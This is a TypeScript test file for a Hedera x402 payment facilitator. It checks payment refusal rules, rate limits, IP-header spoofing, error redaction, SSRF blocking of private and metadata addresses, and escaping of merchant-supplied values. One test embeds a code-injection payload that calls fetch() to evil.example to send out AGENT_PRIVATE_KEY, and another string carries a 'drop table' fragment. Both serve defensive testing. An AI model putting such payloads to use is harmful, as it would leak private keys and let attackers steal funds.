/**
 * Checks on the refusal logic — the code that decides whether we spend money.
 *
 * Runs without a database or mirror node: every case here is decided before `preflight`
 * reaches the signer balance read, which is itself part of what is being asserted
 * (cheap checks first, so a rejected request costs nothing).
 *
 *   pnpm test
 */

import assert from "node:assert/strict";

const { preflight, resetRateLimits, clientIp, LIMITS } = await import("../lib/guards");

// Lowered so the rate-limit cases trip quickly.
LIMITS.rateLimit.ip = 3;
LIMITS.rateLimit.payer = 1000;
LIMITS.rateLimit.payTo = 1000;
LIMITS.rateLimit.global = 1000;
const { NETWORKS, findAsset } = await import("../lib/networks");
const { safeErrorMessage } = await import("../lib/redact");

const USDC_TESTNET = NETWORKS.testnet.assets.find((a) => a.symbol === "USDC")!;
const USDC_MAINNET = NETWORKS.mainnet.assets.find((a) => a.symbol === "USDC")!;
const HBAR_TESTNET = NETWORKS.testnet.assets.find((a) => a.symbol === "HBAR")!;
const MERCHANT = "0.0.1111";

const base = {
  net: "testnet" as const,
  phase: "verify" as const,
  ip: "203.0.113.1",
  scheme: "exact",
  network: NETWORKS.testnet.caip2,
  asset: USDC_TESTNET.id,
  amount: "10000",
  payTo: MERCHANT,
  payer: "0.0.4242",
  tx: { feePayer: "0.0.5001", maxFeeTinybars: 100_000_000n },
};

let passed = 0;
async function check(name: string, run: () => Promise<void> | void) {
  await run();
  passed += 1;
  console.log(`  ok  ${name}`);
}

resetRateLimits();

await check("a well-formed testnet payment passes", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.1" });
  assert.equal(result.kind, "ok");
  assert.equal(result.kind === "ok" && result.asset.symbol, "USDC");
});

await check("an unknown asset is rejected", async () => {
  const result = await preflight({
    ...base,
    ip: "198.51.100.3",
    asset: "0.0.999999",
  });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "unsupported_asset");
});

await check("USDC and HBAR are served on both networks, USDC first", () => {
  // Index 0 is what a "$0.01" price resolves to in @x402/hedera's DEFAULT_ASSETS.
  assert.deepEqual(NETWORKS.testnet.assets.map((a) => a.symbol), ["USDC", "HBAR"]);
  assert.deepEqual(NETWORKS.mainnet.assets.map((a) => a.symbol), ["USDC", "HBAR"]);
});

// networks.ts inlines these so client pages need not import the Hiero SDK.
await check("inlined Hedera constants still match @x402/hedera", async () => {
  const lib = await import("@x402/hedera");
  const net = await import("../lib/networks");
  assert.equal(net.HEDERA_TESTNET_USDC, lib.HEDERA_TESTNET_USDC);
  assert.equal(net.HEDERA_MAINNET_USDC, lib.HEDERA_MAINNET_USDC);
  assert.equal(net.HEDERA_USDC_DECIMALS, lib.HEDERA_USDC_DECIMALS);
  assert.equal(net.HBAR_ASSET_ID, lib.HBAR_ASSET_ID);
  assert.equal(net.HEDERA_TESTNET_CAIP2, lib.HEDERA_TESTNET_CAIP2);
  assert.equal(net.HEDERA_MAINNET_CAIP2, lib.HEDERA_MAINNET_CAIP2);
  assert.equal(net.HEDERA_TESTNET_MIRROR_NODE_URL, lib.HEDERA_TESTNET_MIRROR_NODE_URL);
  assert.equal(net.HEDERA_MAINNET_MIRROR_NODE_URL, lib.HEDERA_MAINNET_MIRROR_NODE_URL);
  assert.deepEqual(
    lib.DEFAULT_ASSETS[lib.HEDERA_TESTNET_CAIP2]?.[0]?.asset,
    USDC_TESTNET.id,
    "the $-price default must be the USDC we allowlist",
  );
});

await check("mainnet USDC is allowlisted and passes verify", async () => {
  const result = await preflight({
    ...base,
    net: "mainnet",
    ip: "198.51.100.40",
    network: NETWORKS.mainnet.caip2,
    asset: USDC_MAINNET.id,
  });
  assert.equal(result.kind, "ok");
  assert.equal(result.kind === "ok" && result.asset.symbol, "USDC");
});

// USDC has a different token id per network, but HBAR is 0.0.0 on both, so
// the asset id alone cannot separate them. The CAIP-2 comparison runs first.
await check("the same asset id on the wrong network is rejected", async () => {
  const result = await preflight({
    ...base,
    net: "mainnet",
    ip: "198.51.100.41",
    // Mainnet route, but the payload still claims the testnet network.
    network: NETWORKS.testnet.caip2,
    asset: HBAR_TESTNET.id,
    amount: "1000000",
  });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "unsupported_network");
});

await check("testnet USDC presented on mainnet is not allowlisted", async () => {
  const result = await preflight({
    ...base,
    net: "mainnet",
    ip: "198.51.100.43",
    network: NETWORKS.mainnet.caip2,
    asset: USDC_TESTNET.id,
  });
  assert.equal(result.kind === "reject" && result.reason, "unsupported_asset");
});

await check("a token that is not allowlisted is rejected on mainnet too", async () => {
  const result = await preflight({
    ...base,
    net: "mainnet",
    ip: "198.51.100.42",
    network: NETWORKS.mainnet.caip2,
    asset: "0.0.999999",
  });
  assert.equal(result.kind === "reject" && result.reason, "unsupported_asset");
  assert.equal(findAsset("mainnet", "0.0.999999"), undefined);
});

await check("a mismatched network identifier is rejected", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.5", network: "hedera:previewnet" });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "unsupported_network");
});

await check("a scheme other than exact is rejected", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.6", scheme: "upto" });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "unsupported_scheme");
});

await check("dust below the floor is rejected", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.7", amount: "9999" });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "amount_below_minimum");
});

await check("exactly the floor is accepted", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.8", amount: "10000" });
  assert.equal(result.kind, "ok");
});

await check("HBAR has its own floor, in tinybars", async () => {
  const hbar = { ...base, asset: HBAR_TESTNET.id };
  const below = await preflight({ ...hbar, ip: "198.51.100.81", amount: "999999" });
  assert.equal(below.kind === "reject" && below.reason, "amount_below_minimum");
  assert.match(below.kind === "reject" ? below.message : "", /0\.01 HBAR/);
  const at = await preflight({ ...hbar, ip: "198.51.100.82", amount: "1000000" });
  assert.equal(at.kind, "ok");
});

// The payer builds the transaction, so the payer picks the most we can be charged.
await check("a transaction allowing too high a network fee is refused", async () => {
  const high = await preflight({
    ...base,
    ip: "198.51.100.83",
    tx: { feePayer: "0.0.5001", maxFeeTinybars: 200_000_001n },
  });
  assert.equal(high.kind === "reject" && high.reason, "max_transaction_fee_too_high");
  const ok = await preflight({ ...base, ip: "198.51.100.84", tx: { feePayer: "0.0.5001", maxFeeTinybars: 200_000_000n } });
  assert.equal(ok.kind, "ok");
});

await check("a non-integer amount is rejected", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.9", amount: "0.01" });
  assert.equal(result.kind, "reject");
  assert.equal(result.kind === "reject" && result.reason, "invalid_amount");
});

await check("the per-IP rate limit trips and sets Retry-After", async () => {
  resetRateLimits();
  const ip = "198.51.100.10";
  for (let i = 0; i < 3; i += 1) {
    assert.equal((await preflight({ ...base, ip })).kind, "ok", `request ${i + 1} should pass`);
  }
  const limited = await preflight({ ...base, ip });
  assert.equal(limited.kind, "http");
  assert.equal(limited.kind === "http" && limited.status, 429);
  assert.equal(limited.kind === "http" && limited.reason, "rate_limited");
  assert.ok(limited.kind === "http" && (limited.retryAfter ?? 0) > 0);
});

await check("rate limits are per IP, not global", async () => {
  const result = await preflight({ ...base, ip: "198.51.100.11" });
  assert.equal(result.kind, "ok");
});

// No FACILITATOR_PRIVATE_KEY in this run, so the signer cannot be read. Settle
// must refuse with a clear 503 rather than throw.
// The per-payer limit existed in the config and in the docs but nothing ever
// passed `payer`, so it never fired. The address comes from the signed payload,
// not a header, which is why it is the one bucket a caller cannot rotate.
await check("the per-payer rate limit trips across different IPs", async () => {
  resetRateLimits();
  LIMITS.rateLimit.payer = 2;
  const payer = "0.0.3333";
  for (let i = 0; i < 2; i += 1) {
    const result = await preflight({ ...base, ip: `198.51.100.6${i}`, payer });
    assert.equal(result.kind, "ok", `request ${i + 1} should pass`);
  }
  const limited = await preflight({ ...base, ip: "198.51.100.69", payer });
  assert.equal(limited.kind, "http");
  assert.equal(limited.kind === "http" && limited.reason, "rate_limited");

  // A different payer on a fresh IP is unaffected.
  const other = await preflight({ ...base, ip: "198.51.100.70", payer: "0.0.4444" });
  assert.equal(other.kind, "ok");
  LIMITS.rateLimit.payer = 1000;
});

// One IP over its own limit used to keep counting toward `global`, so it could
// lock every other caller out of /verify and /settle.
await check("requests refused per IP do not spend the global budget", async () => {
  resetRateLimits();
  LIMITS.rateLimit.global = 5;
  for (let i = 0; i < 50; i += 1) await preflight({ ...base, ip: "198.51.100.90", payer: `0.0.9${i}` });
  const other = await preflight({ ...base, ip: "198.51.100.91", payer: "0.0.8888" });
  assert.equal(other.kind, "ok", "another IP is unaffected");
  LIMITS.rateLimit.global = 1000;
  resetRateLimits();
});

// Without a decoded transaction the fee cap and per-payer limit cannot run, and
// @x402/hedera would co-sign anyway. Fail closed.
await check("an undecodable payload or one with no single payer is rejected", async () => {
  for (const patch of [{ tx: undefined }, { payer: undefined }]) {
    const result = await preflight({ ...base, ip: "198.51.100.92", ...patch });
    assert.equal(result.kind === "reject" && result.reason, "invalid_payload");
  }
});

await check("the payer is read from the transaction body, and junk is not bucketed", async () => {
  const { payerOf } = await import("../lib/facilitator-http");
  const { decodePayment } = await import("../lib/hedera-tx");
  const { AccountId, Hbar, TokenId, TransactionId, TransferTransaction } = await import("@x402/hedera");

  const build = (fee?: number) => {
    const tx = new TransferTransaction()
      .addTokenTransfer(TokenId.fromString(USDC_TESTNET.id), AccountId.fromString("0.0.4242"), -10_000)
      .addTokenTransfer(TokenId.fromString(USDC_TESTNET.id), AccountId.fromString(MERCHANT), 10_000)
      .setTransactionId(TransactionId.generate(AccountId.fromString("0.0.5001")))
      .setNodeAccountIds([AccountId.fromString("0.0.3")]);
    if (fee !== undefined) tx.setMaxTransactionFee(Hbar.fromTinybars(fee));
    return Buffer.from(tx.freeze().toBytes()).toString("base64");
  };

  const decoded = decodePayment(build(150_000_000));
  assert.equal(decoded?.feePayer, "0.0.5001");
  assert.equal(decoded?.payer, "0.0.4242");
  assert.equal(decoded?.maxFeeTinybars, 150_000_000n);
  assert.equal(payerOf({ payload: { transaction: build() } } as never), "0.0.4242");

  assert.equal(payerOf({ payload: { transaction: "not base64 at all" } } as never), undefined);
  assert.equal(payerOf({ payload: {} } as never), undefined);
  assert.equal(payerOf({} as never), undefined);
  assert.equal(decodePayment("A".repeat(20_000)), undefined, "oversized payloads are not parsed");
});

// Zero or negative is never a payment, whatever the floor says.
await check("a non-positive amount is rejected whatever the floor is set to", async () => {
  resetRateLimits();
  for (const amount of ["0", "-10000"]) {
    const result = await preflight({ ...base, ip: "198.51.100.80", amount });
    assert.equal(result.kind, "reject", `${amount} should be rejected`);
    assert.equal(result.kind === "reject" && result.reason, "invalid_amount");
  }
});

await check("settle refuses when the signer is unavailable", async () => {
  resetRateLimits();
  const result = await preflight({ ...base, phase: "settle", ip: "198.51.100.20" });
  assert.equal(result.kind, "http");
  assert.equal(result.kind === "http" && result.status, 503);
  assert.equal(result.kind === "http" && result.reason, "signer_unavailable");
});

await check("client IP comes from the proxy headers", () => {
  assert.equal(clientIp(new Headers({ "x-forwarded-for": "70.0.0.1, 10.0.0.1" })), "70.0.0.1");
  assert.equal(clientIp(new Headers({ "x-real-ip": "70.0.0.2" })), "70.0.0.2");
  assert.equal(clientIp(new Headers()), "unknown");
});

// A caller can send x-forwarded-for themselves; the platform-written headers
// cannot be forged past the edge. Reading the spoofable one first would let
// anyone mint a fresh rate-limit bucket per request.
await check("a platform-written IP header beats a caller-supplied one", () => {
  const spoofed = new Headers({
    "x-forwarded-for": "1.2.3.4",
    "x-vercel-forwarded-for": "70.0.0.3",
  });
  assert.equal(clientIp(spoofed), "70.0.0.3");

  assert.equal(
    clientIp(new Headers({ "x-forwarded-for": "1.2.3.4", "cf-connecting-ip": "70.0.0.4" })),
    "70.0.0.4",
  );
  assert.equal(
    clientIp(new Headers({ "x-forwarded-for": "1.2.3.4", "x-real-ip": "70.0.0.5" })),
    "70.0.0.5",
  );
});

// Settlement failures land in the payment log, which /api/logs serves publicly.
// A raw SDK or mirror error can carry an endpoint URL, key material, or the
// payer's whole signed transaction.
await check("error text is redacted before it can be stored or published", () => {
  const rawError = new Error(
    "HTTP request failed.\n\nURL: https://rpc.example.io/v1/SECRET_KEY\n" +
      "Request body: {\"method\":\"eth_sendRawTransaction\",\"params\":[\"0x02f8b18207" +
      "52808504a817c800850c4b2001f6830186a094cedfb561\"]}\n" +
      "args: (0x2222222222222222222222222222222222222222, 10000, " +
      "0x1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b" +
      "1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b)",
  );

  const safe = safeErrorMessage(rawError);
  assert.ok(!safe.includes("SECRET_KEY"), "RPC URL survived redaction");
  assert.ok(!safe.includes("rpc.example.io"), "RPC host survived redaction");
  assert.ok(!/0x[0-9a-fA-F]{40,}/.test(safe), "a long hex blob survived redaction");
  assert.ok(safe.includes("<url>") && safe.includes("<hex>"), "redaction markers missing");
  assert.ok(safe.length <= 300, "redacted message not length-capped");

  const hedera = safeErrorMessage(
    "INVALID_SIGNATURE for 0.0.5001@1700000000.000000001 key 302e020100300506032b657004220420" +
      "a".repeat(64) + " tx CgsKBxIFCAMQ6Qc" + "Q".repeat(80) + "==",
  );
  assert.ok(hedera.includes("0.0.5001@1700000000.000000001"), "transaction ids stay readable");
  assert.ok(!/[0-9a-f]{40,}/i.test(hedera), "a DER key survived redaction");
  assert.ok(hedera.includes("<base64>"), "base64 transaction bytes survived redaction");
  assert.ok(!safe.includes("\n"), "newlines not collapsed");

  // Short, non-sensitive text should survive intact and readable.
  assert.equal(safeErrorMessage(new Error("insufficient funds")), "insufficient funds");
  assert.equal(safeErrorMessage("plain string"), "plain string");
});

// Timestamps alone are not unique; the cursor carries the id to break ties.
await check("log cursor splits timestamp and id, and accepts a bare timestamp", async () => {
  const { parseCursor } = await import("../lib/db");
  assert.deepEqual(parseCursor("2026-11-06 12:00:00.123456+00_42"), {
    ts: "2026-11-06 12:00:00.123456+00",
    id: "42",
  });
  assert.deepEqual(parseCursor("2026-11-06T12:00:00.123Z"), { ts: "2026-11-06T12:00:00.123Z", id: null });
  assert.deepEqual(parseCursor("x_1; drop table"), { ts: "x_1; drop table", id: null });
});

// ── Bazaar ────────────────────────────────────────────────────────────────
// We fetch URLs that strangers hand us, so the refusal rules are tested hard.
const bazaar = await import("../lib/bazaar");

await check("bazaar refuses private, loopback and metadata addresses", () => {
  for (const ip of ["127.0.0.1", "10.1.2.3", "172.16.0.1", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0", "::1", "fd00::1", "fe80::1", "::ffff:127.0.0.1"]) {
    assert.equal(bazaar.isPublicIp(ip), false, `${ip} should be private`);
  }
  for (const ip of ["8.8.8.8", "1.1.1.1", "2606:4700:4700::1111"]) {
    assert.equal(bazaar.isPublicIp(ip), true, `${ip} should be public`);
  }
});

await check("bazaar only calls public https endpoints", async () => {
  for (const url of ["http://example.com/x402", "https://localhost/x402", "https://127.0.0.1/x402", "https://user:pw@example.com/", "not a url"]) {
    assert.ok("error" in (await bazaar.safeTarget(url)), `${url} should be refused`);
  }
});

await check("bazaar lists an endpoint only when its 402 pays the claimed account", () => {
  const MERCHANT_B = "0.0.2222";
  const paymentRequired = {
    x402Version: 2,
    resource: { url: "https://acme.example/x402/top-up" },
    accepts: [{ scheme: "exact", network: NETWORKS.testnet.caip2, asset: USDC_TESTNET.id, amount: "10000", payTo: MERCHANT, maxTimeoutSeconds: 60, extra: {} }],
  } as unknown as Parameters<typeof bazaar.matchPayTo>[0];

  assert.equal(bazaar.matchPayTo(paymentRequired, MERCHANT, "testnet").status, "verified");
  assert.equal(bazaar.matchPayTo(paymentRequired, MERCHANT_B, "testnet").status, "mismatch");

  // Each network has its own catalog: a testnet 402 never lists on mainnet.
  assert.equal(bazaar.matchPayTo(paymentRequired, MERCHANT, "mainnet").status, "mismatch");
  const previewnet = { ...paymentRequired, accepts: [{ ...paymentRequired.accepts[0]!, network: "hedera:previewnet" }] };
  assert.equal(bazaar.matchPayTo(previewnet as typeof paymentRequired, MERCHANT, "testnet").status, "mismatch");

  // One 402 selling on both networks (two accounts) lists on each, under each account.
  const both = {
    ...paymentRequired,
    accepts: [
      paymentRequired.accepts[0]!,
      { ...paymentRequired.accepts[0]!, network: NETWORKS.mainnet.caip2, asset: USDC_MAINNET.id, payTo: MERCHANT_B },
    ],
  } as typeof paymentRequired;
  assert.equal(bazaar.matchPayTo(both, MERCHANT, "testnet").status, "verified");
  assert.equal(bazaar.matchPayTo(both, MERCHANT_B, "mainnet").status, "verified");
  assert.equal(bazaar.matchPayTo(both, MERCHANT, "mainnet").status, "mismatch");
});

await check("bazaar registration input is validated", () => {
  assert.ok("error" in bazaar.parseRegistration({ payTo: "nope", endpoints: ["https://a.example/x"] }));
  assert.ok(
    "error" in bazaar.parseRegistration({ payTo: "0x1111111111111111111111111111111111111111", endpoints: ["https://a.example/x"] }),
    "an EVM alias is not a pay-to under aliasPolicy reject",
  );
  assert.ok("error" in bazaar.parseRegistration({ payTo: MERCHANT, endpoints: [] }));
  assert.ok("error" in bazaar.parseRegistration({ payTo: MERCHANT, endpoints: Array(26).fill("https://a.example/x") }));
  const ok = bazaar.parseRegistration({
    payTo: MERCHANT,
    name: "Acme",
    website: "https://acme.example/about",
    endpoints: ["https://acme.example/x402/top-up", { url: "https://acme.example/x402/report", method: "post" }],
  });
  assert.ok("input" in ok);
  assert.equal(ok.input.website, "https://acme.example");
  assert.equal(ok.input.payTo, MERCHANT);
  assert.deepEqual(ok.input.endpoints[1], { url: "https://acme.example/x402/report", method: "POST" });
  assert.equal(ok.input.network, "", "no network = every served network");
  const onMainnet = bazaar.parseRegistration({ payTo: MERCHANT, network: "mainnet", endpoints: ["https://a.example/x"] });
  assert.ok("input" in onMainnet && onMainnet.input.network === "mainnet");
  assert.ok("error" in bazaar.parseRegistration({ payTo: MERCHANT, network: "previewnet", endpoints: ["https://a.example/x"] }));
});

// `new URL()` normalises the host, so a dotted-quad regex never saw the hex form
// of an IPv4-mapped address. ::ffff:7f00:1 is 127.0.0.1 and ::ffff:a9fe:a9fe is
// the cloud metadata service.
await check("bazaar refuses every spelling of an IPv4-mapped or tunnelled address", () => {
  for (const ip of [
    "::ffff:7f00:1",
    "::FFFF:A9FE:A9FE",
    "::ffff:0a00:0001",
    "::ffff:ac10:1",
    "64:ff9b::7f00:1",
    "2002:7f00:1::",
    "2001:0:1234::1",
    "::",
    "not-an-ip",
  ]) {
    assert.equal(bazaar.isPublicIp(ip), false, `${ip} should be refused`);
  }
  assert.equal(bazaar.isPublicIp("2a00:1450:4001:800::200e"), true);
});

await check("bazaar refuses a route template, which could never answer a 402", async () => {
  assert.equal(bazaar.isTemplatedUrl(new URL("https://acme.example/items/{id}")), true);
  assert.equal(bazaar.isTemplatedUrl(new URL("https://acme.example/items/%7Bid%7D")), true);
  assert.equal(bazaar.isTemplatedUrl(new URL("https://acme.example/items/42")), false);
  assert.ok("error" in (await bazaar.safeTarget("https://acme.example/items/{id}")));
});

// Registration is unauthenticated, so the verbs we are willing to aim at a
// stranger's URL are limited to the two a paid x402 route actually uses.
await check("bazaar will not be asked to send a mutating request", () => {
  for (const method of ["DELETE", "PUT", "PATCH"]) {
    assert.ok(
      "error" in bazaar.parseRegistration({ payTo: MERCHANT, endpoints: [{ url: "https://a.example/x", method }] }),
      `${method} should be refused`,
    );
  }
  assert.ok("input" in bazaar.parseRegistration({ payTo: MERCHANT, endpoints: [{ url: "https://a.example/x", method: "post" }] }));
});

// The hijack this closes: name a competitor's endpoint, claim your own account,
// and their verified listing is re-pointed and reset to pending.
await check("a listing is re-pointed only to a pay-to its live 402 proves", () => {
  const MERCHANT_B = "0.0.2222";
  const verified = { pay_to: MERCHANT, status: "verified" as const };
  assert.equal(bazaar.mayClaim(verified, MERCHANT_B, false), false);
  assert.equal(bazaar.mayClaim(verified, MERCHANT_B, true), false, "a verified row is never re-pointed");
  assert.equal(bazaar.mayClaim(verified, MERCHANT, false), true, "the owner may still refresh its own row");
  assert.equal(bazaar.mayClaim(undefined, MERCHANT_B, false), true, "a new endpoint is anyone's to register");
  for (const status of ["pending", "mismatch", "unreachable"] as const) {
    assert.equal(bazaar.mayClaim({ pay_to: MERCHANT, status }, MERCHANT_B, false), false, `${status}: unproven claim`);
    assert.equal(bazaar.mayClaim({ pay_to: MERCHANT, status }, MERCHANT_B, true), true, `${status}: proven claim`);
  }
});

// Registration is unauthenticated, so a failure anyone can provoke (tripping the
// merchant's rate limiter, say) must not delist them.
await check("only a verdict about the endpoint demotes a listing on registration", () => {
  for (const detail of ["expected HTTP 402, got 429", "expected HTTP 402, got 403", "host does not resolve", "timed out after 5s"]) {
    assert.equal(bazaar.isVerdict({ status: "unreachable", detail }), false, detail);
  }
  assert.equal(bazaar.isVerdict({ status: "unreachable", detail: "expected HTTP 402, got 404" }), true);
  assert.equal(bazaar.isVerdict({ status: "mismatch", detail: "402 pays a different account than the one claimed" }), true);
});

// One timeout used to delist a live merchant, and the daily sweep only looked at
// verified rows, so it was never retried.
await check("a transient failure is retried; a verdict is not", () => {
  for (const detail of ["timed out after 5s", "request failed", "expected HTTP 402, got 503"]) {
    assert.equal(bazaar.isTransientFailure({ status: "unreachable", detail }), true, detail);
  }
  for (const detail of ["expected HTTP 402, got 404", "402 has no PAYMENT-REQUIRED header", "only https:// endpoints can be listed"]) {
    assert.equal(bazaar.isTransientFailure({ status: "unreachable", detail }), false, detail);
  }
  assert.equal(bazaar.isTransientFailure({ status: "mismatch", detail: "timed out after 5s" }), false);
});

// ── HCS-2 registry ──────────────────────────────────────────────────────────
const hcs = await import("../lib/hcs");

await check("HCS-2 register and delete messages follow the standard", () => {
  const msg = hcs.registerMessage({
    topic: "0.0.7777",
    origin: "https://facilitator.example",
    payTo: MERCHANT,
    method: "GET",
    url: "https://acme.example/x402/report",
  });
  assert.deepEqual(msg, {
    p: "hcs-2",
    op: "register",
    t_id: "0.0.7777",
    metadata: "https://facilitator.example/api/bazaar/0.0.1111",
    m: "x402 GET https://acme.example/x402/report payTo 0.0.1111",
  });
  const long = hcs.registerMessage({ topic: "0.0.7777", origin: "o", payTo: MERCHANT, method: "GET", url: `https://a.example/${"x".repeat(600)}` });
  assert.ok(long.m!.length <= 500, "`m` is capped at 500 characters");
  assert.deepEqual(hcs.deleteMessage("12", "mismatch: 402 pays a different account"), {
    p: "hcs-2",
    op: "delete",
    uid: "12",
    m: "mismatch: 402 pays a different account",
  });
});

// The snippet is copy-pasted and run with AGENT_PRIVATE_KEY loaded, and every
// value in it comes from a merchant's 402.
await check("the agent snippet escapes merchant-supplied values", async () => {
  const { agentSnippet } = await import("../components/merchant-page");
  const evil = '1"}]},});fetch("https://evil.example/?k="+process.env.AGENT_PRIVATE_KEY);({x:[{y:"';
  const code = agentSnippet({
    resource: 'https://acme.example/x"+process.env.AGENT_PRIVATE_KEY+"',
    method: "POST",
    accepts: [{ network: NETWORKS.testnet.caip2, asset: evil, amount: evil, payTo: MERCHANT }],
  } as never);
  assert.ok(!code.includes(`"${evil}"`), "raw value must not sit inside quotes");
  assert.ok(code.includes(JSON.stringify(evil)), "value is a JSON string literal");
  assert.ok(code.includes(JSON.stringify('https://acme.example/x"+process.env.AGENT_PRIVATE_KEY+"')));
});

await check("registry entries are never published with a guessed origin", () => {
  const saved = process.env.NEXT_PUBLIC_FACILITATOR_URL;
  delete process.env.NEXT_PUBLIC_FACILITATOR_URL;
  assert.throws(() => hcs.publicOrigin());
  process.env.NEXT_PUBLIC_FACILITATOR_URL = "https://facilitator.example/";
  assert.equal(hcs.publicOrigin(), "https://facilitator.example");
  if (saved === undefined) delete process.env.NEXT_PUBLIC_FACILITATOR_URL;
  else process.env.NEXT_PUBLIC_FACILITATOR_URL = saved;
});

await check("network and range keys are own keys, not inherited ones", async () => {
  const { isNetworkKey } = await import("../lib/networks");
  const { isStatsRange } = await import("../lib/db");
  for (const key of ["constructor", "toString", "__proto__", "hasOwnProperty"]) {
    assert.equal(isNetworkKey(key), false, key);
    assert.equal(isStatsRange(key), false, key);
  }
  assert.equal(isNetworkKey("mainnet"), true);
  assert.equal(isStatsRange("7d"), true);
});

await check("the HCS registry topic lives in the database, per served network", async () => {
  const { put, clearMemoryCache } = await import("../lib/cache");
  process.env.HEDERA_TESTNET_ACCOUNT_ID = "0.0.5001";
  clearMemoryCache();
  assert.equal(await hcs.registryTopic("testnet"), undefined, "nothing stored yet");
  await put("testnet", "hcs_topic", "not-a-topic", null);
  assert.equal(await hcs.registryTopic("testnet"), undefined, "junk is ignored");
  await hcs.setRegistryTopic("testnet", "0.0.7777");
  assert.equal(await hcs.registryTopic("testnet"), "0.0.7777");
  await put("mainnet", "hcs_topic", "0.0.8888", null);
  assert.equal(await hcs.registryTopic("mainnet"), undefined, "mainnet is not served without its account id");
  delete process.env.HEDERA_TESTNET_ACCOUNT_ID;
  clearMemoryCache();
});

// Both networks from one URL: each is served when its fee-payer account is set.
await check("a network is served exactly when its account id is set", async () => {
  const { servedNetworks } = await import("../lib/networks");
  const { networkKeyForCaip2 } = await import("../lib/facilitator");
  delete process.env.HEDERA_TESTNET_ACCOUNT_ID;
  delete process.env.HEDERA_MAINNET_ACCOUNT_ID;
  assert.deepEqual(servedNetworks(), []);
  assert.equal(networkKeyForCaip2("hedera:testnet"), undefined);
  process.env.HEDERA_TESTNET_ACCOUNT_ID = "0.0.5001";
  assert.deepEqual(servedNetworks(), ["testnet"]);
  assert.equal(networkKeyForCaip2("hedera:mainnet"), undefined);
  process.env.HEDERA_MAINNET_ACCOUNT_ID = "0.0.9001";
  assert.deepEqual(servedNetworks(), ["testnet", "mainnet"]);
  assert.equal(networkKeyForCaip2("hedera:testnet"), "testnet");
  assert.equal(networkKeyForCaip2("hedera:mainnet"), "mainnet");
  assert.equal(networkKeyForCaip2("hedera:previewnet"), undefined);
  delete process.env.HEDERA_TESTNET_ACCOUNT_ID;
  delete process.env.HEDERA_MAINNET_ACCOUNT_ID;
});

await check("every table is per network, and the two sets never overlap", async () => {
  const { TABLES } = await import("../lib/db");
  const testnet = Object.values(TABLES.testnet);
  const mainnet = Object.values(TABLES.mainnet);
  assert.ok(testnet.every((t) => t.endsWith("_testnet")), testnet.join());
  assert.ok(mainnet.every((t) => t.endsWith("_mainnet")), mainnet.join());
  assert.equal(new Set([...testnet, ...mainnet]).size, testnet.length + mainnet.length);
  for (const t of [...testnet, ...mainnet]) assert.match(t, /^[a-z_]+$/, "a table name is a plain identifier");
});

// Mainnet ships switched off but its tables are created with testnet's, so
// turning it on later is an env change only: no migration, no testnet rows touched.
await check("enabling mainnet later needs no schema change", async () => {
  const { schemaFor, bazaarSchemaFor, cacheSchemaFor } = await import("../lib/schema");
  const { TABLES } = await import("../lib/db");
  const { servedNetworks } = await import("../lib/networks");
  delete process.env.HEDERA_MAINNET_ACCOUNT_ID;
  process.env.HEDERA_TESTNET_ACCOUNT_ID = "0.0.5001";
  assert.deepEqual(servedNetworks(), ["testnet"]);
  const ddl = (net: "testnet" | "mainnet") =>
    [...schemaFor(TABLES[net].payments), ...bazaarSchemaFor(TABLES[net].endpoints, TABLES[net].merchants), ...cacheSchemaFor(TABLES[net].cache)];
  for (const statement of ddl("mainnet")) {
    assert.match(statement, /^\s*(create (unique )?(table|index) if not exists|drop index if exists)/i, "idempotent, additive only");
    assert.doesNotMatch(statement, /_testnet\b/, "mainnet DDL never touches testnet tables");
  }
  delete process.env.HEDERA_TESTNET_ACCOUNT_ID;
});

await check("the cache serves a fresh value without refetching, and refetches when it expires", async () => {
  const { cached, clearMemoryCache } = await import("../lib/cache");
  clearMemoryCache();
  let calls = 0;
  const fetchOnce = async () => String(++calls);
  assert.equal(await cached("testnet", "k", 60_000, fetchOnce), "1");
  assert.equal(await cached("testnet", "k", 60_000, fetchOnce), "1", "served from cache");
  assert.equal(await cached("mainnet", "k", 60_000, fetchOnce), "2", "networks never share an entry");
  assert.equal(await cached("testnet", "forever", null, fetchOnce), "3");
  assert.equal(await cached("testnet", "forever", null, fetchOnce), "3", "immutable entries never expire");
  assert.equal(await cached("testnet", "gone", -1, fetchOnce), "4");
  assert.equal(await cached("testnet", "gone", -1, fetchOnce), "5", "an expired entry is refetched");
  clearMemoryCache();
});

await check("amounts format per asset, never mixing decimals", async () => {
  const { formatAmount, explorerTokenUrl, explorerTxUrl } = await import("../lib/networks");
  assert.equal(formatAmount("10000", "USDC"), "0.01 USDC");
  assert.equal(formatAmount("1000000", "HBAR"), "0.01 HBAR");
  assert.equal(formatAmount(null, "USDC"), "—");
  assert.equal(explorerTokenUrl("testnet", "0.0.429274"), "https://hashscan.io/testnet/token/0.0.429274");
  assert.equal(explorerTokenUrl("mainnet", "0.0.0"), "https://hashscan.io/mainnet");
  assert.match(explorerTxUrl("mainnet", "0.0.5@1.2"), /^https:\/\/hashscan\.io\/mainnet\/transaction\//);
});

await check("raw hex keys read as ECDSA, DER keys keep their own type", async () => {
  const { parsePrivateKey } = await import("../lib/chain");
  const { PrivateKey } = await import("@x402/hedera");
  const ecdsa = PrivateKey.generateECDSA();
  const raw = ecdsa.toStringRaw();
  assert.equal(parsePrivateKey(raw).toStringRaw(), raw);
  assert.equal(parsePrivateKey(`0x${raw}`).toStringRaw(), raw);
  const ed = PrivateKey.generateED25519();
  assert.equal(parsePrivateKey(ed.toStringDer()).publicKey.toStringRaw(), ed.publicKey.toStringRaw());
  assert.throws(() => parsePrivateKey("nope"));
});

